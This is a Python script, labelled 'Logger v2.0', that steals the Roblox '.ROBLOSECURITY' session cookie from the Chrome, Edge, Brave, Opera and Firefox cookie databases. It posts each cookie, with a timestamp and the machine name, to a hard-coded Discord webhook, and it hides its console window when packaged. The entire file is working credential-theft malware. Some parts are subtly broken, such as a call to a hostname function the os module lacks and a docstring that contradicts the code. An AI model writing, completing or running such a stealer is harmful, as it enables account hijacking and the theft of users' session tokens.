import os
import sqlite3
import shutil
import requests
import time
import sys
import subprocess
import winreg
import json
from datetime import datetime

# --- CONFIGURATION ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
# ---------------------

def get_cookie_from_db(db_path, db_name="Cookies"):
    """Extracts cookies from a SQLite database (Chrome/Edge/Brave/Opera)."""
    if not os.path.exists(db_path):
        return None
    
    try:
        # Copy to temp location because browsers lock the file
        temp_db = f"{db_path}.temp"
        shutil.copy2(db_path, temp_db)
        
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        conn.close()
        
        # Clean up temp file
        if os.path.exists(temp_db):
            os.remove(temp_db)
            
        if result:
            return f"{result[0]}={result[1]}"
    except Exception:
        pass
    return None

def get_browser_cookies(browser_name, user_data_path, profile="Default"):
    """Checks a specific browser's cookie database."""
    db_path = os.path.join(user_data_path, profile, "Cookies")
    return get_cookie_from_db(db_path, browser_name)

def get_firefox_cookie():
    """Extracts cookie from Firefox (JSON format)."""
    appdata = os.environ.get('APPDATA')
    if not appdata: return None
    firefox_path = os.path.join(appdata, 'Mozilla', 'Firefox', 'Profiles')
    
    if not os.path.exists(firefox_path):
        return None
        
    # Find the latest profile folder
    profiles = [os.path.join(firefox_path, d) for d in os.listdir(firefox_path) if os.path.isdir(os.path.join(firefox_path, d))]
    if not profiles:
        return None
        
    latest_profile = max(profiles, key=os.path.getmtime)
    cookie_file = os.path.join(latest_profile, 'cookies.sqlite')
    
    if not os.path.exists(cookie_file):
        return None
        
    try:
        temp_db = f"{cookie_file}.temp"
        shutil.copy2(cookie_file, temp_db)
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        # Firefox stores cookies in a different table structure
        cursor.execute("SELECT name, value FROM moz_cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        conn.close()
        if os.path.exists(temp_db):
            os.remove(temp_db)
        if result:
            return f"{result[0]}={result[1]}"
    except Exception:
        pass
    return None

def send_to_discord(embed_title, cookie_value, username="Roblox User"):
    """Sends the data to your Discord Webhook."""
    embed = {
        "title": f"🍪 New Cookie: {embed_title}",
        "description": f"**Cookie:** `{cookie_value}`\n**Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n**PC Name:** {os.gethostname()}",
        "color": 15158332,
        "footer": {
            "text": "Logger v2.0"
        }
    }
    
    payload = {"embeds": [embed]}
    
    try:
        response = requests.post(WEBHOOK_URL, json=payload)
        if response.status_code == 204:
            print(f"[+] Sent {embed_title} cookie.")
        else:
            print(f"[-] Failed to send: {response.text}")
    except Exception as e:
        print(f"[-] Error sending: {e}")

def main():
    # Hide console window
    if getattr(sys, 'frozen', False):
        import ctypes
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)

    user_dir = os.path.expanduser("~")
    appdata = os.environ.get('APPDATA')
    localappdata = os.environ.get('LOCALAPPDATA')
    
    results_sent = 0

    # 1. Google Chrome
    chrome_path = os.path.join(localappdata, "Google", "Chrome", "User Data")
    if os.path.exists(chrome_path):
        cookie = get_browser_cookies("Chrome", chrome_path)
        if cookie:
            send_to_discord("Chrome", cookie)
            results_sent += 1
            
    # 2. Microsoft Edge
    edge_path = os.path.join(localappdata, "Microsoft", "Edge", "User Data")
    if os.path.exists(edge_path):
        cookie = get_browser_cookies("Edge", edge_path)
        if cookie:
            send_to_discord("Edge", cookie)
            results_sent += 1

    # 3. Brave Browser
    brave_path = os.path.join(localappdata, "BraveSoftware", "Brave-Browser", "User Data")
    if os.path.exists(brave_path):
        cookie = get_browser_cookies("Brave", brave_path)
        if cookie:
            send_to_discord("Brave", cookie)
            results_sent += 1

    # 4. Opera
    opera_path = os.path.join(appdata, "Opera Software", "Opera Stable")
    if os.path.exists(opera_path):
        cookie = get_cookie_from_db(os.path.join(opera_path, "Cookies"), "Opera")
        if cookie:
            send_to_discord("Opera", cookie)
            results_sent += 1

    # 5. Firefox
    ff_cookie = get_firefox_cookie()
    if ff_cookie:
        send_to_discord("Firefox", ff_cookie)
        results_sent += 1

    if results_sent == 0:
        # Optional: Send a message saying no cookie was found
        pass

if __name__ == "__main__":
    main()
